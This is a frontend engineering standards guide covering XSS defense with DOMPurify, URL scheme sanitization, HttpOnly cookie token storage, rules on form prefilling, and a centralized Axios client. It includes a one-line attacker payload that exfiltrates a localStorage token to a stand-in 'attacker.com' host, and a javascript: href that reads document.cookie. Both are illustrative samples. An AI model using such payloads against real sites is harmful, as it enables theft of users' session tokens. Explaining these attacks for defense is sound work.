# Deep Systems Reference: XSS Defense, Cookie Security, Forms Hygiene & Live Data Integration

This guide establishes the non-negotiable systems engineering standards for defending client-side applications against Cross-Site Scripting (XSS), securing authentication credentials and cookies, enforcing clean form input hygiene (never prefilled), and integrating live backend APIs via Axios with zero runtime mocks.

## Frontend API verification gate

- For frontend changes that depend on backend behavior, review the published OpenAPI specification or `docs/API_DOCUMENTATION.md` and smoke-test the affected endpoints in the appropriate environment before implementing the dependent integration. Record the live verification evidence for the affected flow.
- If an affected contract or endpoint is unavailable, identify the blocker for the backend owner and continue independent work. Production integration requires real provider or backend responses.
- For copy, layout, accessibility, and other UI changes that can be implemented and verified independently of backend behavior, proceed with the project's applicable UI checks. If a change affects an API-dependent behavior, such as form submission or validation driven by a server response, apply the live verification gate to that flow.

---

## 1. Cross-Site Scripting (XSS) Prevention & DOM Sanitization

### A. The 3 XSS Attack Vectors
1. **Stored XSS:** Malicious script is saved in the database (e.g. user profile bio or comment) and later executed in other users' browsers.
2. **Reflected XSS:** Malicious script is reflected off the web server via URL query parameters or form inputs (e.g. search term echoed into the page without escaping).
3. **DOM-based XSS:** Client-side JavaScript reads data from an untrusted source (e.g. `location.search` or `location.hash`) and writes it directly to the DOM via unsafe execution sinks (`innerHTML`, `document.write`, `eval()`).

### B. Safe Rendering vs Unsafe Execution Sinks
Modern template engines (React JSX, Vue templates, Svelte) automatically escape strings before rendering:
```jsx
// SAFE: React automatically escapes characters: < becomes &lt;
<div>{userInput}</div>
```

#### The Danger Zones:
- **React:** `dangerouslySetInnerHTML={{ __html: dirtyString }}`
- **Vue:** `<div v-html="dirtyString"></div>`
- **Svelte:** `{@html dirtyString}`
- **Vanilla JS:** `element.innerHTML = dirtyString;`

### C. Mandatory DOMPurify Sanitization
Whenever rich HTML must be rendered (e.g., markdown output, rich text emails, user descriptions), it MUST be filtered through DOMPurify with strict tag and attribute allowlists:
```typescript
import DOMPurify from 'dompurify';

export function sanitizeHtml(untrustedHtml: string): string {
  return DOMPurify.sanitize(untrustedHtml, {
    ALLOWED_TAGS: [
      'b', 'i', 'em', 'strong', 'a', 'p', 'ul', 'ol', 'li',
      'code', 'pre', 'blockquote', 'h3', 'h4'
    ],
    ALLOWED_ATTR: ['href', 'target', 'rel', 'class'],
    ALLOW_DATA_ATTR: false,
    ADD_ATTR: ['target', 'rel'], // Force target="_blank" and rel="noopener noreferrer"
  });
}
```

### D. URL Scheme Sanitization
Parse web-navigation targets against a trusted application base URL and allow only HTTP(S). The URL parser normalizes embedded controls before the scheme check. Relative paths, queries and fragments remain supported; handle product-required mailto/tel actions with their own explicit protocol policy. For return-to redirects, also enforce the intended same-origin/path policy; a protocol allowlist alone is not an open-redirect control:
```typescript
// VULNERABLE: <a href="javascript:alert(document.cookie)">Click Here</a>

export function sanitizeHref(value: string, trustedBaseUrl: string): string {
  try {
    const parsed = new URL(value, trustedBaseUrl);
    return ['https:', 'http:'].includes(parsed.protocol) ? parsed.href : '#';
  } catch {
    return '#';
  }
}
```

---

## 2. Cookie Security & Credential Storage

### A. The Inherent Vulnerability of `localStorage`
Many web tutorials store JWT access and refresh tokens in `window.localStorage`.
- **The Vulnerability:** `localStorage` has no access control or origin boundary within the same page. If a single third-party script, NPM dependency, or minor XSS flaw executes, it can read all keys in `localStorage` in one line of code:
  ```javascript
  // Attacker payload:
  fetch('https://attacker.com/steal?token=' + localStorage.getItem('token'));
  ```

### B. Hardened `HttpOnly` Cookies (BFF Persistence) + Stateless Bearer API Transport
Protected upstream backend APIs authenticate via Bearer credentials. Browser-facing BFF routes authenticate the HttpOnly session and enforce their own authorization and CSRF controls before forwarding. HttpOnly prevents direct JavaScript cookie reads; it does not prevent active XSS from performing authenticated actions:
1. **Browser Persistence via BFF `HttpOnly` Cookie:** Persist the session/refresh token in a BFF cookie (e.g., Next.js Route Handler / Server Action) with strict security attributes:
   ```http
   Set-Cookie: auth_refresh_token=<cryptographic_token>; Path=/; Max-Age=86400; Secure; HttpOnly; SameSite=Lax
   ```
2. **Separate Browser and Upstream Transport:** Browser Axios calls same-origin BFF routes without reading credentials. The server-only BFF client attaches Bearer authorization upstream. A decoupled SPA may use a short-lived in-memory access token with a protected HttpOnly refresh route, but active same-page XSS can still steal that access token.
3. **The 3 Crucial Cookie Flags:**
   - **`HttpOnly`:** Prevents client-side scripts from reading the cookie via `document.cookie`, blocking direct cookie reads without preventing authenticated actions by active XSS.
   - **`Secure`:** Instructs the browser to only transmit the cookie over encrypted HTTPS connections.
   - **`SameSite=Strict` (or `Lax`):** Withholds the cookie on cross-site POST/PUT requests.

### C. Decoupled & Mobile Storage Standards
When building decoupled mobile apps (React Native, Flutter):
- Use hardware-backed secure storage:
  - **iOS:** Keychain (via `expo-secure-store` or `flutter_secure_storage`).
  - **Android:** Keystore / EncryptedSharedPreferences.
- Inject `Authorization: Bearer ${token}` via the centralized Axios/Dio request interceptor on every API call.

---

## 3. Forms Hygiene: Creation vs Edit Prefilling Rules & Disabled Submit States

### A. Creation Forms: Zero Prefilled Values
- **Rule:** Form fields on creation/new screens (initial registration, new checkout, new item creation, new payout/transfer wizard, modal creators) must **NEVER be prefilled** with default or demo values (e.g., `value="user@example.com"`, `value="Password123!"`, or dummy names).
- **Rationale:**
  - Real users frequently submit prefilled values by accident.
  - Prefilled values disguise validation bugs and prevent proper state testing.
  - Auto-filling demo credentials on production screens looks unprofessional and creates security confusion.

### B. Authorized Exceptions Where Prefilling IS Required
1. **Update / Edit Workflows:** When editing existing records (profile details, organization settings, scheduled payout intervals, bank details, item listings), the form MUST be prefilled with the entity's current live data from the API so the user can see and modify existing attributes.
2. **Existing or Previously Collected Data:** In multi-step wizards or checkout funnels where user information has already been collected in earlier steps or already exists in the authenticated user profile (e.g. name, verified email, phone, billing address), prefill these fields to streamline the user experience and eliminate redundant typing.

### C. Conditionally Disabled Continue & Submit Buttons
- **Rule:** Continue and Submit buttons must remain **disabled** until all required fields, personal information (PI), and validation criteria are fully processed and filled.
- **Implementation:**
  - Bind button `disabled={!isFormValid || isSubmitting}` attribute.
  - Apply accessible ARIA attributes (`aria-disabled={!isFormValid}`).
  - Provide distinct visual disabled styling (e.g. `opacity-50 cursor-not-allowed pointer-events-none`).
  - Enable the button smoothly as soon as all required inputs satisfy validation schemas.

### D. Accessible Placeholder & Floating Label Standards
All creation inputs must initialize with an empty string (`""`) and utilize clear, helpful, accessible `placeholder="..."` hints:
```tsx
// HARDENED FORM INPUT EXAMPLE
<div className="space-y-1.5">
  <label htmlFor="payout-amount" className="text-sm font-medium text-foreground">
    Payout Amount
  </label>
  <div className="relative">
    <span className="absolute left-3 top-1/2 -translate-y-1/2 text-muted-foreground">$</span>
    <input
      id="payout-amount"
      type="number"
      value={amount}
      onChange={(e) => setAmount(e.target.value)}
      placeholder="e.g. 500.00"
      className="w-full pl-8 pr-4 py-2 bg-background border border-border rounded-md text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 focus:ring-primary"
      aria-describedby="amount-helper"
    />
  </div>
  <p id="amount-helper" className="text-xs text-muted-foreground">
    Enter the amount to transfer to your primary checking account.
  </p>
</div>
```

---

## 4. Live Data Fetching & Centralized Axios Client

### A. The API Confirmation Handshake Protocol

Apply the [frontend API verification gate](#frontend-api-verification-gate). For affected integrations, smoke-test the endpoint and verify the response envelope against the published contract. Production components must consume real responses. Keep mock data in test fixtures.

### B. Production-Grade Centralized Axios Configuration
Create a single centralized Axios instance (e.g., `src/lib/axios.ts` or `src/services/apiClient.ts`):
```typescript
import axios, { AxiosError, InternalAxiosRequestConfig } from 'axios';

export const apiClient = axios.create({
  baseURL: process.env.NEXT_PUBLIC_API_URL || process.env.VITE_API_URL || '/api/v1',
  headers: {
    'Accept': 'application/json',
    'Content-Type': 'application/json',
  },
  timeout: 15000, // 15-second timeout
});

// Request Interceptor: Attach Stateless Bearer Token
apiClient.interceptors.request.use(
  (config: InternalAxiosRequestConfig) => {
    const token = getAuthToken(); // Retrieved from memory or secure storage
    if (token && config.headers) {
      config.headers.Authorization = `Bearer ${token}`;
    }
    return config;
  },
  (error) => Promise.reject(error)
);

// Response Interceptor: Unified Error Handling & Redirection
apiClient.interceptors.response.use(
  (response) => {
    // Return the standard unwrapped data envelope
    return response.data;
  },
  async (error: AxiosError<{ message?: string; error?: { message?: string } }>) => {
    const status = error.response?.status;
    const errorMessage =
      error.response?.data?.error?.message ||
      error.response?.data?.message ||
      'An unexpected network error occurred.';

    if (status === 401) {
      // Handle session expiration: clear local token state and redirect to login
      handleUnauthorizedRedirect();
    }

    if (status === 403) {
      console.error('Permission denied: Insufficient privileges.');
    }

    if (status === 409) {
      console.warn('Conflict: Concurrent mutation in flight or duplicate key.');
    }

    error.message = errorMessage;
    return Promise.reject(error); // Preserve status, field errors, headers and cancellation identity.
  }
);
```

### C. Triad State Machine for Every Async Widget
Every async widget, data table, and profile card must gracefully handle the 3 lifecycle states:
1. **Loading State:** Dimensionally accurate skeleton loaders that match the target cards, preventing Cumulative Layout Shift (CLS).
2. **Error State:** Friendly error message with an actionable **"Retry"** button that re-executes the query without full page refresh.
3. **Empty State:** Illustrated empty state with a clear value proposition and primary action CTA (e.g., "No payout schedules found. Create your first automated schedule").

### D. Dynamic Live Fetching for Fees, Settings & Caps (Zero Stale Data)
- **Mandate:** Dashboards, billing screens, fee calculators, transaction caps, tier limits (Tier 0/1/2 limits), and system configuration settings must **ALWAYS fetch live values dynamically from the API** (`GET /api/v1/settings`, `GET /api/v1/fees`, `GET /api/v1/limits`).
- **Strict Prohibition on Hardcoded Financial Constants:** Never hardcode fee percentages (e.g., "1.5% + ₦100" or "$0.30"), transaction caps, withdrawal limits, or escrow timing rules as static strings or constants in client code.
- **Rationale:** Financial regulations, payment gateway tariffs, and operational risk limits fluctuate. Hardcoded numbers lead to stale data, user disputes, ledger imbalances, and regulatory non-compliance. Always synchronize with the backend single source of truth.
